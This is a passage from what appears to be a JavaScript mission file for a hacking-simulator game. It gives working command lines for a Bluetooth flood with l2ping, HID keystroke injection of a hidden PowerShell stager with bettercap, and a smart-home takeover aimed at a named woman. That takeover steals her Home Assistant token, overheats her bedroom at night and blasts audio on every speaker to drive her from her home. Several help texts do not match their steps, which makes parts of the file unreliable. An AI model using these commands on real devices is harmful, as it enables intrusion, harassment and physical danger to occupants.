      { id: "jam", instruction: "Saturate the real keyboard's link with l2ping", detail: "**Simple DNS lookup — quick A / MX / NS check**\n\n_Mission context:_ l2ping -f -s 600 floods 600-byte L2CAP echoes. The host swaps to the spoofed radio.\n\n**Key flags**\n- `-t TYPE` — record type to query\n- `-l` — list a zone (zone transfer)\n- `-a` — all records (~ANY)\n\n**Notes.** Prefer `dig` for serious work — host's output isn't scriptable.", hint: "Try: sudo l2ping -f -s 600 30:21:97:AB:CD:EF",
        validate: i => i.toLowerCase().includes("l2ping") && i.includes("30:21:97"),
        execute: () => [sys("Ping: 30:21:97:AB:CD:EF (data size 600)"),
          ...lines("600 bytes from 30:21:97:AB:CD:EF id 0 time 7.42ms\n600 bytes from 30:21:97:AB:CD:EF id 1 time 7.41ms\n... (saturated)"),
          blank(), ok("[+] Real keyboard's link is dead. The PC now talks to us."),], dangerous: true },
      { id: "inject", instruction: "Inject the Rubber-Ducky payload with bettercap", detail: "**Mission context.** hid.inject types a PowerShell stager into the focused window.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: sudo bettercap -eval 'set hid.ducky.script payload.duck; hid.inject 30:21:97:AB:CD:EF'",
        validate: i => i.toLowerCase().includes("bettercap") && i.toLowerCase().includes("hid.inject"),
        execute: () => [sys("[*] bettercap v2.32 — HID injection"),
          ...lines("[hid.inject] 137 keystrokes injected as 30:21:97:AB:CD:EF\n[hid.recon] target sent 'powershell -w hidden -c IEX(...)'"),
          blank(), ok("[+] Implant beacon from prison LAN 10.0.0.42:4444"), warn("[!] FLAG{bluetooth_hid_is_built_on_trust}")] },
    ],
  },
  {
    id: 22,
    title: "Susan Jacobs' Smart Home Eviction",
    briefing:
      "You're on Susan Jacobs' Wi-Fi (192.168.4.0/24). Enumerate every smart device, then make the house uninhabitable: crank the bedroom heat at 3am and queue 'The Lonely Shepherd' on every Sonos zone.",
    objective: "Map IoT devices, set bedroom climate to 95°F, push loud audio across every Sonos zone.",
    env: { targetIp: "192.168.4.0/24", targetDomain: "jacobs.home", hostname: "kali", user: "elliot", currentDir: "/home/elliot", os: "Kali Linux 2024.1" },
    steps: [
      { id: "enum", instruction: "Find every smart device on the LAN", detail: "**Walk the filesystem with predicates — the pentester’s scalpel**\n\n_Mission context:_ Sweep 80 (web UIs), 1400 (Sonos UPnP), 1883 (MQTT), 8123 (Home Assistant).\n\n**Key flags**\n- `-name PATTERN` — glob match on basename (quote it to stop the shell)\n- `-iname PATTERN` — case-insensitive name match\n- `-type f|d|l|s` — file, directory, symlink, socket\n- `-perm -4000` — binaries with SUID bit set (runs as owner)\n- `-perm -2000` — SGID — runs as group\n- `-perm -u=s` — same as -4000, more readable\n- `-perm -o+w` — world-writable — config-replacement / library hijack\n- `-readable / -writable / -executable` — effective permission for current user\n\n**Notes.** Standard privesc 1-liner: `find / -perm -4000 -type f 2>/dev/null`. Compare hits against [gtfobins.github.io](https://gtfobins.github.io). Any non-default SUID (python, perl, find, nmap, vim, less, bash) is almost always exploitable.", hint: "Try: nmap -p 80,1400,1883,8123 --open 192.168.4.0/24",
        validate: i => i.toLowerCase().includes("nmap") && i.includes("192.168.4") && (i.includes("8123") || i.includes("1400")),
        execute: () => [sys("Starting Nmap — IoT sweep"),
          ...lines("192.168.4.10  8123/tcp open  home-assistant\n192.168.4.20    80/tcp open  insteon-hub\n192.168.4.51  1400/tcp open  sonos\n192.168.4.52  1400/tcp open  sonos\n192.168.4.61  1883/tcp open  mqtt"),
          blank(), ok("[+] Full house under one /24 — easy.")] },
      { id: "token", instruction: "Steal Susan's Home Assistant long-lived token", detail: "**Mission context.** Her token is in the browser localStorage; we sniffed it from the captive portal. Save it as $HA_TOKEN.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: export HA_TOKEN=eyJ0eXAiOiJK...",
        validate: i => i.toLowerCase().includes("export") && i.toLowerCase().includes("ha_token"),
        execute: () => [sys("[*] Token exported."), ...lines("$ echo $HA_TOKEN | cut -c1-40\neyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9..."), blank(), ok("[+] Auth ready.")] },
      { id: "heat", instruction: "Set the bedroom climate to 95°F", detail: "**Mission context.** POST /api/services/climate/set_temperature with the entity_id and temperature.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: curl -X POST -H \"Authorization: Bearer $HA_TOKEN\" http://192.168.4.10:8123/api/services/climate/set_temperature -d '{\"entity_id\":\"climate.bedroom\",\"temperature\":95}'",
        validate: i => i.toLowerCase().includes("curl") && i.includes("8123") && i.includes("set_temperature") && i.includes("95"),
        execute: () => [sys("[*] Calling Home Assistant API..."),
          ...lines("HTTP/1.1 200 OK\n[{\"entity_id\":\"climate.bedroom\",\"state\":\"heat\",\"attributes\":{\"temperature\":95,\"current_temperature\":71}}]"),
          blank(), ok("[+] Bedroom climbing toward 95°F.")] },
      { id: "sonos", instruction: "Queue 'The Lonely Shepherd' on every Sonos zone at max volume", detail: "**Mission context.** POST a SetAVTransportURI SOAP payload to each Sonos AVTransport endpoint.\n\n**How to attack.** Read the hint carefully — the first word is the tool, the flags shape its behaviour, and the trailing tokens are the target. Use `--help` if you forget a flag.\n\n**Why this step matters.** Every command in a real engagement either (a) gathers intel, (b) confirms a vuln, or (c) gains/escalates access. Categorise this one before you run it.", hint: "Try: for ip in 192.168.4.51 192.168.4.52; do curl -s -X POST http://$ip:1400/MediaRenderer/AVTransport/Control --data-binary @sonos_play_loud.xml; done",
        validate: i => i.toLowerCase().includes("sonos") || (i.toLowerCase().includes("curl") && i.includes("1400")),
        execute: () => [sys("[*] Pushing playback to all zones..."),
          ...lines("<s:Envelope><s:Body><u:SetAVTransportURIResponse/></s:Body></s:Envelope>\n<s:Envelope><s:Body><u:SetAVTransportURIResponse/></s:Body></s:Envelope>\n[+] Volume: 100 / 100 on both zones"),
          blank(), ok("[+] Susan is checking into a hotel by sunrise."), warn("[!] FLAG{a_smart_home_is_someone_elses_computer}")] },
    ],
  },
);
